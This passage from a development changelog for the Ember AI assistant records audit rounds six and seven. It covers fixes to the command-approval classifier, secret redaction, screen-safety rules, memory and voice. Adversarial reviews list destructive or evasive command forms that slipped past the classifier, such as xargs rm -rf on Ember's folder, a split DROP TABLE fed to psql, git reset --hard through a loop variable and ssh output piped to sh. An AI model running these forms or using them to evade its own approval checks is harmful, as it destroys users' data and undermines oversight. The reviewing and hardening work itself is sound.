Ask box open laid the answer under the field (companion-c5-1); echo or printf handed Ember's folder in a variable to
`xargs rm -rf`, a downloaded patch or a pull from an address carried no mark, everyday parallel builds asked, and "at
the root of frontend/" placed nothing, so ./build was deleted as asked (commands-remote-c5-1, -c5-4, -r5-3, -r5-2); and
an edited request threw away a draft a Stop had given back, a declined step went on another step's row, and Home's held
edit adopted a host that answers 404 to everything (home-c5-1, tasks-approvals-c5-1, integrations-c5-1).

Nine areas scored under 9 from either rater. The integrator planned packages for them and for the P3 regressions
elsewhere in six lanes, each worked one package after another as in round five: P (commands: the classifier's parsing,
then the words a request is matched to), Q (memory, then integrations), R (safety and privacy, then tasks and
approvals), S (listening, then speaking), T (the companion, accessibility, then Home) and U (reliability and platform,
install and docs, then first run). It gave memory's package every guard phrasing and code shape reported under safety
and integrations (memory-i6), listening's every line a screen reader is told without Ember's name, Home's included
(voice-listening-i6), and integrations Projects' own refusal words (integrations-i6). Each package was to be read by a
regression reviewer and repaired, and the repairs read and repaired again.

**Cut short.** A usage limit stopped the round after each lane's first package. Lanes P, Q and S merged with no review
(4e6a7a8, feb7973, 5d6b1c8); R and U merged after their reviewer's pass and its repairs, with the second repair stopped
(8db5d77, 85fb9fd; U's unfinished change left out); and T after its reviewer and two of the repairs, before the repair's
final gate (aaf0ab0). No second package ran, so the words, integrations, tasks and approvals, speaking, accessibility,
Home, install and docs and first run got no work this round. The six packages reported 83 items: 35 fixed, 10 partly and
38 skipped (routing notes, owner decisions, native checks and items another package owned).

**What the first packages did.** Commands (lane P, M12): what echo, printf or another printer prints into the next
command or a file is that command's input, and only what goes to the terminal is shown, so Ember's folder held in a
variable is refused again through `echo "$d" | xargs rm -rf` and PowerShell's pipe (commands-remote-c5-1, -v5-2, -r4-5);
a download Ember can't name asks "Downloads to a file Ember can't name." and marks its folder (anywhere when it can't
tell which), and an applied patch or a pull from an address marks the files it changes (-r5-1, -c5-2, -c5-4);
redis-cli's and mongosh's input and SQL files fed with `<` are judged (-c5-3); awk and sed count as text readers only
when their programs neither run nor write (-r5-4); a default's text is a value for Ember's refusal, so the XDG idiom is
refused (-v4-4, partly); dos2unix -n, sort -o, split, tar pipes and zips carry a download (-c2-2, partly); and processor
counts attached or given to make, cmake, ctest, pytest, sort and gradle run (-r5-3), with the variable counts the last
phase took back (below). Memory (lane Q): the guard is fail closed again for a literal under a key named for a secret,
wherever the key sits (`holdsUnder`, at most 40 lines and 2 KiB), and for call, index, XML and attribute pairs; the
redactor hides a password given to a program's short option (`OPTION_PASSWORDS`), so Projects, task views and memory
refuse the line and command output hides it; a secret said as changed, current or to be, with its service or under a
router's label is refused; and prompts, labels, credential-free addresses and requests that name a type pass
(safety-privacy-r5-1, -c5-1, -c5-2, -1, memory-r5-1 to -r5-3, integrations-r4-1). On 16,328 files of 24 KiB or less,
refused files went from 435 to 415, none newly refused, at about 1.5 times the guard's time. `memoryAsk` answers a bare
"from memory" again where only Ember's memory can be meant, and the remember note follows a ", remember" tag only after
a fact about the user (memory-c5-1, -c5-2). Safety (lane R): on Linux, the window of a program that is only a password
prompt (`PROMPT_APP`: pinentry, ssh-askpass, polkit agents, gcr's prompter, by WM_CLASS) counts as an open prompt,
focused or not (`Perception.promptOpen`), so the request's context, describe_screen and perceive read nothing and every
step is refused, failing closed on a window stack it can't read (safety-privacy-3's remainder); Apps & privacy's
commands line never says "other computers and commands on this computer" (-r4-2); and a held lockdown draws each switch
it turns off as off (-w5-2). Listening (lane S): the natural voice's line is said through its own held status line
(`#natural-live`), and a voice already on stays on while it loads again after `VOICE_IDLE_MS` (voice-listening-c5-1,
closing -c3-1's residue); the lines Home says by themselves are worded without the name, and the new ones woke Ember 0
of 40 times on the real models against 35 to 40 for the old (-r5-1); and Voice Match teaching asks again for a phrase
said as its prompt showed (`QUICK_PHRASE_WAIT_MS`; -r5-2). The companion (lane T): Read all with the box open may go
above or below it, cut a line at a time to the tallest clear place where nothing fits whole (`bubbleCut`, at least three
lines), ending at 0 px² in eight setups against 22,192 to 57,528 (companion-c5-1); the box offers no reply to an offer
Read all cuts off (-c5-2); and what it shows keeps off the task cards (`clearOfCards`; -r5-1, partly: 1024×768 Larger is
left). Reliability (lane U, M11 for Windows): a powershell.exe that a policy blocks is a failed start, with plain words
and the back-off (reliability-performance-r5-1); the start-up dialog gives Windows its own advice and says to reinstall
or report when starting again can't help (-c5-2); and CI's resting-cost budget runs on the C API the packages listen on
(`footprint.mjs --native`, 850 MB) with a WebAssembly run kept at 950 MB, and fails when the voice process fell back to
WebAssembly or didn't listen through its sample (-c5-1, -v6-1, -w6-1). docs/ASSISTANT.md's figures are measured: about
700–790 MB natively and 900–950 MB on WebAssembly with Home open, 11–15 % of a core awake (without the Copilot runtime,
about 100 MB more, which footprint.mjs doesn't start: round seven).

**Reviews and repairs before the merge.** An independent reviewer read each lane's round-six commits that had merged
unreviewed or whose review the limit cut (findings -x6-N), a repair agent fixed each with a test seen failing first, a
second reviewer read the repairs (-y6) and a second repair fixed what it found; for commands, memory, listening and the
companion a third reviewer read those (-z6), a third repair followed, and a last reviewer checked it before each merge
(-q6). They found 20, 18, 14 and 13 problems, and the first repair also took lane U's -w6-1, left by its stopped second
repair. The first found, among others, a job count's variable the shell split into a deploy target, printf's octal
escapes passing for plain text, a password two lines under its label or after "rotated" or "see" kept, a quoted
passphrase taken for UI text, Listen once's line still waking Ember, and an answer read in full lying under the reopened
box. Two P1 regressions came from the repairs themselves: the one that ended printed text at a NUL let `printf 'DR\0\nOP
TABLE users;\n' | psql app` run its DROP, and the one that parsed redis-cli's options out of a variable let `--rdb`
write over Ember's settings.json (commands-z6-1, -z6-2). Both were reverted (a8b04f9, 3cc3341), so a NUL-separated read
loop over Ember's folder asks again rather than being refused, and `O='-h db'; redis-cli $O INFO` asks, saying it
changes data, where main runs it. A third P1, a MySQL password after a Windows prompt, a comment mark, markup or a
quoted mysql.exe path still shown (memory-z6-1), was fixed (e2f316a). Safety's in-lane second review found its repair
drawing Hear me more clearly off and the voice as Kitten Nano under a held lockdown while Ember still used them until a
restart, so a 482 MB download couldn't be stopped (safety-privacy-w6-1, -w6-2), and b8bec38 reverted it. Listening's
last reviewer found the line that named Teach as "the button below" pointing at Listen once (voice-listening-q6-2), and
9918cf8 put back "Teach your voice again, …". The resting-cost run's DevTools calls got a test with a fake socket, so a
page that closes during the sample can't hang it (reliability-y6-1).

**Commands held to main.** Each review of the command repairs found more commands that ran where main asks, so the last
phase took one rule: nothing may decide less safely than main (4d64d3a, the audit's baseline). A fixed comparison ran
every probe command the reviews had gathered, about 7,000 forms, and main's own 3,784-case corpus through the classifier
and the run_command flow, on main and on the tree; it began at 1,115 lines that decided less safely than main. Where a
rule couldn't be held it was narrowed to main's. A job count is only a number, a processor count's substitution or
arithmetic of numbers, quoted or not, so one held in a variable and attached to its option asks whatever the command set
it to, while one given apart from make's `-j` runs, both as on main (f1bf100, which replaces the variable counts of
f2e0739, 8d9a2e2, f31e822, 16737fd and 36ac73c; commands-q6-3, -q6-5, -a7-1). A read, mapfile, readarray, select or
getopts over text Ember can't see, and a for over a pattern, a variable or a substitution, ask (f637cb2; -a7-2). A loop
or if that changes the folder, sets a variable, holds a `[[ … ]]` test or anything that asks keeps main's question and
is never announced (3f37dea, `holdsFlow`; -b7-1 to -b7-4). Those two narrow round one's read-through of loops (d4d7ebe),
which judged a body once in the folder the line starts in, so `for i in 1 2; do sed -i … ember/settings.json; cd
~/.config; done` edited Ember's settings on its second pass with no question (-b7-1, P1). After the merge a review found
that a written-out loop's words reach only Ember's own refusal, never the judging of its body, so `for f in --hard; do
git reset $f; done` ran as `git reset --hard` with no question (commands-c7-1), and c2bce75 took loops back to main's: a
bash or sh loop on a command line (`for`, `while`, `until`) always asks first, as on main, however plain its body, with
the loop's own words ("Ember can't tell exactly what this does."); Ember's own folder named in a loop is still refused
first, and an ordinary `if` still runs. Two forms main ran are refused: `patch -d`, `--directory` or `--di` into Ember's
folder, and `cd --` or `pushd --` into it (0d3ae58, a28ab38; -a7-3, -a7-4, -b7-5). At a48f234 main's corpus had 0
commands decided less safely and 3 more safely, and the probe corpora's 320 looser lines (the classifier and the flow
counted apart) were 141 commands: 139 job counts written as a processor count or arithmetic of numbers, each run by main
with a plain number; one written-out for loop whose body main runs written out; and `cd -- ~/.config/ember`, which the
tree refuses but the comparison ranks below an unknown verdict. After c2bce75 the loop is gone: the flow's 160 looser
lines are 140 commands, the 139 job counts and `cd --`, and main's corpus is still 0 worse and 3 stricter. An
adversarial reviewer tried about 1,600 more forms against main; what it found is fixed above or left below.

**Merges.** Lanes P, Q, R, S, T and U merged in that order, then b8bec38, the repairs (f7b35ec, be5c59b, 6880ad4,
cd1a9ae, 3fc0b66), the second repairs (c959a43, 5d9639e, f2c2e0b) and the commands phase (a48f234): 106 commits, 15 of
them merges; c2bce75, which made every loop on a command line ask, merged after them. Every merge applied cleanly, with
no cross-lane resolution needed: the integrator had kept each lane to its own files, and the lanes whose second packages
would have shared files with others (accessibility and Home with listening's strings) never ran. The one conflict was
inside a8b04f9's revert of 93cdbbb, in the commands guide's list of printf escapes, which kept a2dbf36's.

**Consent and departures.** No consent text or version changed (`CONSENT_VERSION` 7, `FEATURE_CONSENT_VERSION` as round
one left it). No departure from §2: every package says so, and the commands phase only moved decisions back to main's or
tightened them (§2 "Commands"). Against main, two kinds of command decide more loosely: a job count written as a number,
a processor count or arithmetic of numbers, which main runs as a plain number, and an `if` on a command line that sets
no variable, changes no folder and holds no command Ember has anything to say about, where main asked for every `if`. A
loop read through the same way wasn't safe, since its body is judged once and its words reach only Ember's own refusal
(`for f in -delete; do find . $f; done` ran where main asks; commands-c7-1), so c2bce75 made every loop ask again, as on
main. Corrected in round seven: the count of two kinds was untrue. The comparison's corpus then held no xargs batch and
no printed SQL, and at 6b750a2 it found 245 commands decided less safely than main outside job counts: 120 a plain `if`,
the rest printed text piped into database clients and xargs, job options with no count, `${VAR:?}` in a test and `time`
before an assignment. Round seven closed them (below).

**Left.** From the last reviews: a MySQL password in a list of a program's arguments (a compose file's exec-form
healthcheck, a subprocess list, `docker inspect`'s Test array) is neither hidden nor refused, also so on main
(memory-q6-1, P2); network notes with no key are refused once a DHCP range, a subnet, a date or a router model follows
another field (-q6-2), and so are pretty-printed sign-up forms whose next line is a hint or a template expression
(-q6-3); a password after "salted" between commas or "min." with its full stop is kept (-q6-4), as is a Wi-Fi key
labelled "Key:" on the line after the network's name (-q6-5); and a keep test pins a demo password under a second
password field (-q6-6). After Forget my voice the screen reader reads the focused Teach button, whose label and
description name Ember, over the announcement, and through speakers that woke Ember and was sent as a request, as it did
before round six (voice-listening-q6-1, P2); and "Teach your voice again" can still read as training the person's own
voice (-z6-1). Commands, each also so on main: an empty options variable before redis-cli's command runs it, and
commands on its input with it (`O=''; redis-cli $O FLUSHALL`; commands-q6-1); `env -C . sh < deploy.sh` runs a script
Ember never reads (-q6-2); a variable in an option's attached value is judged as a path only for Ember's own refusal, so
`d=~; tar -C "$d" -xf /tmp/x.tar` and `curl -o"$d" …` run, the download unmarked, so running it later asks nothing; a
job count given apart as a substitution or a variable read from a file (`xargs -P $(cat jobs.txt) echo`) is split into
words that become options and a command; a NUL-separated read loop that deletes Ember's folder asks rather than refuses;
`patch -d ~ -p0 < p` runs, since a write into the home folder itself doesn't ask; a shell script's loops are still read
through and judged once in the folder the script starts in (`judgeScripts`), where holding them as on the command line
would be stricter than main; `optIs` takes a long option only from three letters, so another tool's two-letter
abbreviation of a file or folder option would be missed (none found beyond patch's `--di`); `xargs
--process-slot-var=PATH` runs; and lane P's first package left a remote added in an earlier command, copies through
inline code, PowerShell's `foreach` (commands-remote-c3-2), sh -c's "$0", a cd before a pattern and `find -exec` (-v4-4)
and its native SSH, WSL and PowerShell checks (commands-remote-6). The comparison's script ranks a verdict it doesn't
know above a refusal. Stricter than main, and left as such: redis-cli with its options held in a variable asks as a
change even for a read (`O='-h db'; redis-cli $O INFO`). No package reached commands-remote-r5-2 (P2: "at the root of
frontend/" still places nothing), home-c5-1 (P2), -r5-1 and -c5-2, tasks-approvals-c5-1 (P2) and -c5-2,
integrations-c5-1 (P2), -r5-1 and -r5-2, accessibility-visual-r5-1 and -c5-1, voice-speaking-r5-1, -r5-2, -c5-1 and
-c5-2, install-docs-c5-1 to -c5-3, and first-run-r5-1 and -c5-1. Partly fixed or skipped in the packages: the box clear
of the cards at 1024×768 Larger (companion-r5-1); "The Wi-Fi is BlueSky99" and "The alarm is 4821" (memory-1) and
"Forget Jenkins" (memory-c1-1); a held lockdown that reaches Hear me more clearly and the voice only after a restart
(b8bec38's follow-up); X11 prompts known only by their title (safety-privacy-3); rp-4's resting rate; Try again on
Home's Problem row and the crash notice's actions (reliability-performance-c1-1, -r2-2); an unknown state for a hung
pyatspi import (rp-1); the 12-second doubt (voice-listening-1, -r2-1); and a microphone chooser (-v2). The owner
decisions stand as round five left them, safety's #1 to #5 among them. Still to check natively: the prompt programs'
windows on GNOME 3.32 with platform-python 3.6; real screen readers for every line said without the name and for
teaching on headphones; AppLocker's block and the start-up dialog on a real Windows PC; the resting cost on the RHEL 8
target with the C API; and the first CI runs of el8's two footprint budgets.

### Product audit fixes, seventh round (2026-11-11)

After round six each area was rated again at 6b750a2 in the same way, by a re-rater and an adversarial challenger
working apart. Their scores out of 10 (re-rater, then challenger) were: commands, WSL and SSH 7.0 and 6.5; safety and
privacy 8.7 and 8.0; memory 8.6 and 8.2; tasks and approvals 8.8 and 8.3; models, providers, extensions and projects 8.6
and 8.4; listening 8.4 and 8.6; Home 8.6 and 8.5; speaking 8.8 and 8.5; first run and setup 8.9 and 8.6; accessibility
and copy 8.8 and 8.8; reliability and platform 8.8 and 8.8; the companion and Ask 9.2 and 9.1; and install, docs and
developer experience 9.2 and 9.1. They found 70 new items: 4 P1, 13 P2 and 53 P3 as their finders rated them (the
challenger put commands-remote-r7-2 at P2 and voice-listening-r7-1 at P3), and confirmed the items round six never
reached as still open. Three of the P1s were commands': xargs with `-n` or `-L` was judged as one command, so `printf
'status\npush --force\n' | xargs -L1 git` ran its second batch unjudged, a regression against main
(commands-remote-r7-1); sqlite3's short dot-commands and the files a database client writes ran programs and wrote over
Ember's settings with no question, as on main (-c7-1); and a download named from an address Ember can't see whole, or
saved by `wget -x`, marked the wrong file or none, so running it asked nothing (-c7-3, widening round six's open -r6-1).
The fourth was safety's: with Work without asking on, Enter in any web form's field labelled "…address", "URL" or
"location" went unasked and submitted the form (safety-privacy-c7-1). Among the P2s, controls that grant access, bid,
book, bet or change who can see something went unasked under a standing "Always", and a button with no name was clicked
whatever sat around it (safety-privacy-r7-1, -c7-2); a step queued in the same reply acted in the app after the user's
"Not now" (tasks-approvals-c7-1); a fact forgotten within a minute of being said came back, and replaced facts stayed on
disk and reached Copilot though Settings could neither show nor forget them (memory-c7-1, -c7-2); Test connection said
"Connected" to a web page and a held edit adopted it, and Projects looked ready with the organisation's
`features.actions` off (integrations-c7-1, -r7-1); first run passed a model name the service doesn't list
(first-run-c7-1); Teach started with no working microphone (voice-listening-r7-1); a Spanish reply often went to a
French voice (voice-speaking-c7-1); a program merely named echo was trusted as the shell's (commands-remote-c7-2); the
approval window's "Risky step" tag was 2.9:1 in light windows (accessibility-r7-1); and the README said 600 MB of memory
where 700 to 950 MB was measured (reliability-r7-1). The challenger's comparison with main also failed at 6b750a2,
against round six's own record (commands-remote-r7-2, -c7-4; below).

Eleven areas scored under 9 from either rater. The integrator planned twelve packages in five lanes, each worked one
package after another in its own worktree, two agents at a time: P (commands: safety, then loops and the words a request
is matched to), Q (memory, then integrations), R (safety and privacy, then tasks and approvals), S (listening, Home,
then first run) and T (speaking, accessibility, then reliability with install and docs). The companion had no P1 or P2
and got no package. Each package went the same way: a fix with a test seen failing first, an adversarial regression
reviewer (findings -x7-N), a repair, a second reviewer (-y7-N), and a last step that fixed or reverted any P1 or P2 the
round's own commits had caused, and designed nothing new. The fix agents reported 99 items: 71 fixed, 13 partly, 13
skipped and 2 not reproduced. The round is 124 commits, 5 of them merges: 68 fixes, 39 repairs, 10 from the last step
and 2 after the merge.

**What the packages did.** Commands, safety (lane P, M12): each xargs batch is judged as its own command, up to 32, and
with `-s`, `-x`, `-E` or a count that is no number the input is judged as unseen, as on main (0b84e9a;
commands-remote-r7-1); every sqlite3 or duckdb dot-command asks unless it only shows things and is written whole, and
psql's `-o` and `-L`, mysql's `--tee`, `--pager` and `--init-command`, `source`, `\gexec` and writefile() ask or, onto
Ember's files, are refused (86ee2ed; -c7-1, on the tools' documentation: none is installed here); a download saved under
a name Ember can't read off the command (an address in a variable, one fed through xargs or a loop, `git clone $REPO`,
curl's `file[1-3].sh`) asks and marks its folder, `wget -x` marks the host's folder, `http -d` asks, fetched text
written through a variable marks its file, and `node .` asks when the folder's entry file is a download (6ea28c5; -r6-1,
-c7-3, -i6a); only the bare names echo and printf count as the shell's (d0c7a0a; -c7-2); printed text into psql, mysql,
sqlite3, duckdb, `make -f -` or `awk -f -` asks ("It runs the text another command prints into it."), and a `${HOME:?}`
word is judged both as the folder and as the unseen word main saw, keeping the stricter (1b9de06; -r7-2); and a place
said after the name in the user's words ("at the root of frontend/", "next to frontend", "on the server"), or a `cd ..`
before the step, makes it ask instead of announcing (7b496e8; -r5-2, with -c3-1, -i5b and -i6b partly: 45 phrasings
probed). Commands, loops and words: a simple `[[ … ]]` test outside an `if` or a loop is judged as its `[ … ]` form
(63f6ff1; -r6-2's test half; its loop half was reverted, below); a file handed over by `gh run download`, a bucket,
`kubectl cp`, `docker cp`, `scp "$H:run.sh" .` or `ssh host cat x > x` counts as a download, and `ssh host … | sh` says
it downloads code and runs it (90e2d64; -r7-3); and the card says "May run a file downloaded in this task: …" when the
file that runs has no name Ember knows (329e05b, 94d2164; -r6-4, partly: it still asks). Memory (lane Q): the redactor
hides, and memory and Projects refuse, a password that is its own element of a list of arguments (a compose exec-form
healthcheck, a subprocess list, `docker inspect`'s Test array, a YAML list), at 75 to 200 ms for 1 MiB of each new shape
against 11 to 110 ms, still linear (636b977; memory-q6-1); a Forget holds its words back from any batch of waiting turns
that begins within two minutes, in RAM only (276f290; -c7-1); Settings › Memory lists replaced facts as "No longer true
since <date>" with their own Forget, counts them, and forget_memory reaches them (41377c4; -c7-2), with a summary's
earlier wordings left out and forgotten with it (1cb1716; -x7-4); nothing new is kept while memory.json can't be read,
and a second broken file goes to memory.json.broken.2 (7251821, 6f45589; -r7-1, -r7-2); and the guard refuses recovery
and one-time codes with no "is", "wifi pass …", a value after an aside or "min.", a "Key:" under its network's name, a
UK sort code with its account number, a National Insurance number and a mother's maiden name (1b4e090, d5b0d15; -r7-5,
-q6-4, -q6-5, -c7-3, -x7-2, and -x7-3 partly), with -r7-3 and -r7-4 fixed in e08cde8 and e128ba3. Integrations: an edit
of the provider in use to an address that answers 404, 405 or 501, or 200 with no model list, saves nothing until a
third button, "Use it as typed", and the working provider keeps its key until then (48208e9; integrations-c5-1, -c7-1);
a model list is read as an array under `data` or `models`, a bare array, models keyed by id or an array of models under
another name (5c17e3f; -x7-1), and the button goes when the address, type, Azure API version or key changes (40b955e;
-x7-2); Projects says the organisation turned it off (9ac22e1; -r7-1); a 404 from the user's own provider that names no
model says the address may be wrong, and one that names the model in a service's own wording says it is the model
(e7e91cf, 50c1013; -r7-2, -x7-3); and a refused project command says which of four reasons holds (7e0a330; -i6, partly),
with -r7-3 in f918a70. Safety (lane R): `goesSomewhere` covers only a browser's own address bar, GNOME Web's, Falkon's,
Arc's and their like included but not SeaMonkey's, and a one-line search box whose name holds no risky or acting word
and that isn't on a payment page (2578aa6, 0e5ffd9; safety-privacy-c7-1, -x7-3); 43 more labels ask every time, and on
Linux "Move to Wastebasket", "Rubbish Bin" and "Bin", English only (c9c91d8; -r7-1); a button with no letter or digit in
its name is judged by the named form, panel or group it sits in, never by a row, cell, link or heading named by its
content, and in a page one with no name asks as Ember's doubt, the worker now setting `onPage` for clicks and toggles
(300d783, 804c1fc; -c7-2, -x7-5 to -x7-7); the payment-page rule of 2026-11-01 read `inPage`, which the worker sets only
for keys and typed text, so it had never fired for a real click, and now does (d2b12cb); card-detail, cardholder and
pass-phrase fields are never typed into, in TypeScript and the sidecar's list (ff3bfeb; -r7-2, partly); SendGrid,
DigitalOcean and Twilio keys, a Docker config's auth and a .netrc entry with a login or a dotted host are hidden
(019af17, 4415b0d; -r7-3, partly, -x7-2); and under a lockdown Sign in starts nothing at GitHub, a held one telling a
message sent from Home to restart Ember (370170d; -c7-3), with -r7-4 in 7019d61. Tasks and approvals: a step sent in the
same reply as one that was turned down, unanswered, refused or failed does nothing in the app and asks nothing, and the
reply's finish_task is held back, on the runtime's `toolRequests` and a count taken as each call is queued (6c30cb5;
tasks-approvals-c7-1: 0 clicks after the no, where there was 1); a declined or refused step shows on its own row by the
runtime's call id (6b66344; -c5-1, which round five recorded as fixed and which was still open with two calls in one
reply); the card's live line names the step at work (31bff66; -r7-1); and a refused progress note, read or card view
holds nothing back (9fd91b6; -x7-2). Listening (lane S): the composer's line is "Thinking… The reply will appear
above.", the button is "Teach my voice" with a name-free description, and three more lines lose the name; read by the
test-only Ryan voice into an idle wake microphone on the real models, without a speakers' stream, all eight new lines
woke Ember in 0 of 20 placements, against 18 of 20 for the old Teach button with its description and 20 of 20 for the
“Hey Ember” switch (49e4edf, 6d1ede3; voice-listening-r6-1, -q6-1, -r6-2's Teach half, -r6-3, -c7-1); Teach is refused
while the microphone isn't working, the line staying until Ember listens again and said at each press, and a microphone
lost mid-teaching ends it at once (dd16031, f70815d; -r7-1, -x7-2); "Request heard." is said once, after a spoken answer
too (3701330, 5e2378a; -r6-4, -x7-1); and focus goes to Listen once as listening starts (d5e3b11; -r7-2). Home: the
Features line says what is in force under policy, a lockdown, missing models or a microphone error, and "Checking…"
until the first status, with Try again after five failed tries (198ff18, f1005ba; home-r6-1, -r7-2); an edited send puts
the set-aside draft back, and Edit chosen during an earlier send keeps its Cancel edit (a20ee60; -c5-1, -c7-2); offline
while signed in says Copilot can't be reached, and an unverifiable certificate points to Models & connections (dcc3a11,
ac82f15; -r7-1, -x7-2); a held lockdown offers Restart Ember through a sender-checked `ember:restart` that acts only
while `admin.held` (6abd645, b58f215; -r7-3, -r6-2); and the narrow section row keeps the open pane's link in view, 0 px
outside where it was 788 px at 500 px wide (6bfe02f, 1fdea2a; -c7-1, -x7-1). First run: Start says “Setup is finished.”
and lands on Home's status line, the last step is “Ready to start” with a “Start” button, and 3 spoken lines that named
Ember are 0 (07d8d2a; first-run-r6-1, not replayed through audio); the provider check fails on a model name the service
doesn't list and names what it lists, only on a list read whole (at most 50 ids, never Azure, never one that says more
follows) and never for a name the service takes but lists differently (773d94f, c737097, f456a59; -c7-1, -x7-1, -x7-2);
and -r7-3, -r7-2 and -c7-3 are fixed in 471ae4b, b53fb39 and 7192d50. Speaking (lane T): "Read it out", "say that
again", "repeat that" and "tell me again" say the last thing Ember said once, a finished task's result included, change
no setting, write nothing to the conversation and never speak over a question, Home's composer saying "Reading the last
answer out." (ddb1c8a, 22bf581; voice-speaking-r6-1, -c7-2 partly, -x7-2 to -x7-4); ties between Latin-script languages
are broken by the request's language, then letters only one of them writes, so of 15 Spanish sample replies 0 go to a
French voice where 5 did (0b9ed19; -c7-1), and Italian samples go from 6 of 10 to 10 of 10 and German from 3 of 7 to 5
of 7 (3e07545; -r7-1, partly); a second Hear Ember with no working voice answers in 3 to 8 s, not 12 (76e2e88; -r6-2);
an English answer's closing question after a passage in another language is said in Ember's voice (cb1a77e; -c7-3); and
paths through dot folders, task boxes, inline tags, footnote marks and common entities are said sensibly (0e07c6c,
c88d505; -r7-2 and -r7-3, partly, -x7-5). Accessibility: the "Risky step" tag takes `--on-accent` on `--yellow`,
measured in Chrome at 5.85:1 in light, 7.57:1 in light with Increase Contrast and 13.04:1 in dark, where it was 2.88:1
and 2.22:1 (6204630; accessibility-r7-1), and one `::placeholder` rule gives Home's 15 placeholders 4.82:1 to 5.58:1 in
dark and at least 4.89:1 in light (b3156b6; -r7-2, -r7-3). Reliability, install and docs: the README asks for about 900
MB idle and listening and about 1.1 GB on WebAssembly, and docs/DEVELOPING.md records the Copilot runtime, 97 to 105 MB,
which footprint.mjs leaves out, so the sums are 792–890 MB on the C API and 1,039–1,052 MB on WebAssembly (009b5f6;
reliability-r7-1, -c7-1; the footprint budget was not run again); STATUS.md's days, a wholly unreadable settings.json,
the marketplaces warning, "Connected again" under Send only after a refusal for want of a connection, a conversation the
runtime couldn't save on a full disk, the gate's kill-switch deadline step (a line added to CLAUDE.md), `node
eval/run.mjs --help` and three test switches are fixed in d130452, a3883af, 335f640, 0d7244e with c5a8ce8, fa8c168 with
d88aee2, 456a335, c1ddece and 8f7efe7 (reliability-r7-2 to -r7-4, the last partly, -c7-2, -c7-3, -x7-1, -x7-2,
install-docs-r7-1, -c7-1, -c7-2).

**Reviews, repairs and reverts.** The first reviewers found 45 problems in the fixes (8 P1, 15 P2, 22 P3) and the second
37 in the repairs (5 P1, 12 P2, 20 P3). All eight first P1s were commands' and all were repaired: seen input unjudged
again with `-x`, `-s` or `-E`, and with `-i` beside `-L` (5b340bf: of 74,488 generated xargs forms none decides less
safely than main); `wget -xnH` and `git clone URL ./sub/"$d"` losing main's mark (1eb93ba); a `${HOME:?}` word inside an
`if` (8b3e1f6); compressor counts and `time x=1 sh -c …` (337ce77, 576097a); and three ways the written-out loop judged
another word than the one zsh or bash runs (c9e0267). The second reviews found five more P1s. In commands' first
package, `if ! …` with a word Ember can't see ran where main asked for more than the `if`, 785 commands in the
comparison; ee0b7aa makes any `if` with a `!` on a command keep the `if`'s own words and ask, as main did, and closed
four smaller gaps (`wget -x` with the default port written, more than 32 lines to `xargs -I`, psql's backslash commands
past comments and dollar quotes, and `psql -Atc` or `mysql -Ne` clusters); nothing was reverted there. In the loops
package the unrolled reading, which judged a short `for` over written-out words pass by pass, dropped a redirection in
front of a body's first command (`for f in a; do >~/.bashrc echo $f; done` wrote over ~/.bashrc with no question), let
the list's word supply printf's `-v` and missed `BASH_ALIASES='…'` with no subscript (the loops package's -y7-1 to
-y7-3); ce86a03 reverted it with the three repairs built on it and the suite that ran it (63f6ff1's loop half, c9e0267,
6e3ea54, 7a88e1b), so every `for`, `while` and `until` on a command line asks again, as on main, and
commands-remote-r6-2's loop half is open again. In memory, the repair that learnt a forgotten fact said again on purpose
compared one name from each side, so a fact forgotten seconds after it was said came back whenever the two models named
its subject differently (memory-y7-1, P1): 9629391 reverted 8e2c6a5 whole, reopening memory-x7-5 (P3). ebe966e reverted
8b0848b whole, because `args.push("--password", "hunter2")` and tuples were no longer hidden (-y7-2), reopening
memory-x7-1 (P2): Projects refuses a source file that only declares an option named like a secret, and command output
hides `["--token", "none"]`. 3291ae0 put back two patterns of d5b0d15, the "Key:" line under a network and the National
Insurance number, the latter with only a case-insensitive flag added (-y7-3, -y7-4), reopening those parts of
memory-x7-3: "Network: eth0" then "Key: value3" and "NI flight BA 12 34 56 A" are refused again. In safety, three
repairs had narrowed more than their finding asked: 881bf97 reverted 7553c6c ("Sell BTC", "Reserve table" and "Purge
cache" went unasked; safety-privacy-y7-1), a2ed6cb reverted 990bbd6 ("Amazon.com Checkout", "PayPal Checkout" and "Make
a payment - Barclays" were no longer payment pages on a real click; -y7-2) and a1a9d38 reverted 66643a3 ("Turn off
anyway" and "Disable Secure Boot" went unasked in a protection's window; -y7-3). They reopen safety-privacy-x7-1, -x7-4
and -x7-8 whole and "Search email" of -x7-3: a headline link "Reserve Bank raises interest rates again", a tab "Email"
or a menu's "Allow Editing" asks every time as something the user didn't ask for and puts the task back to asking; every
control in a page whose title only mentions a payment asks, with no reason given; and "Disable Line Numbers" asks in a
window titled "Security review notes.txt". In tasks, the repair that let a command that only exited non-zero hold
nothing back also counted a Ctrl+C typed in the command window, or a signal, as running to its end
(tasks-approvals-y7-1); b8d770d reverted that exemption, so behind a routine `grep -q` that finds nothing the commands
sent with it are dropped again and the model must send them again (-x7-1's command half). In speaking, the repair that
kept a French or Chinese answer's own sentence in its voice gated Ember's voice on how the answer opened, so after
"Sure." the closing "Shall I reply to it?" went to the passage's Spanish voice for 16 of 19 openers
(voice-speaking-y7-1); 2adce35 reverted that gate and kept the narrowing that can only keep more in the answer's voice,
so "Er heißt Gone with the Wind.", with none of German's short words, goes to Ember's English-only voice again (-x7-1,
partly). Integrations, listening, Home, first run, accessibility and reliability had only P3s at their second review and
no last step.

**Commands held to main.** Round six's record that only two kinds of command decided more loosely than main (4d64d3a)
was untrue. At 6b750a2 the same comparison found 245 commands decided less safely outside job counts: 120 were a plain
`if`, the departure round six recorded, and the rest printed text piped into database clients and xargs, job options
with no count, `${VAR:?}` in a test and `time` before an assignment. This round held every package to the comparison,
run before each commit with every probe the reviews gathered added to its corpus. On the merged tree it ran 73,654 cases
(main's 3,784-case corpus, 27,899 generated and 41,971 gathered from the reviews) through the classifier and the
run_command flow: 0 commands decide less safely than main outside the allowed kinds, and main's own corpus is 0 looser
and 3 stricter. The allowed kinds are now three: a job count written as a number, a processor count's substitution or
arithmetic of numbers; a plain `if` with no `!`, which sets no variable, changes no folder and holds no command Ember
has anything to say about; and a simple `[[ … ]]` test, each such line proved against main's decision for its `[ … ]`
form (2,730 lines in lane P's last run). The comparison's cross-check on the merged tree listed five compressor commands
(`xz -T $(nproc)`, `pigz -p $(nproc)` and the like with nothing else to pack) that ran where main asks even with a plain
number, and b31482a judges the word after the option as a file again. Stricter than main on purpose: `curl -O "$URL"`,
`wget $URL`, `xargs curl -O` and `http -d` ask at the download; every sqlite3 dot-command off the show-only list and
psql backslash commands outside the describe list ask; "on <something>" after a file's name in the user's words asks
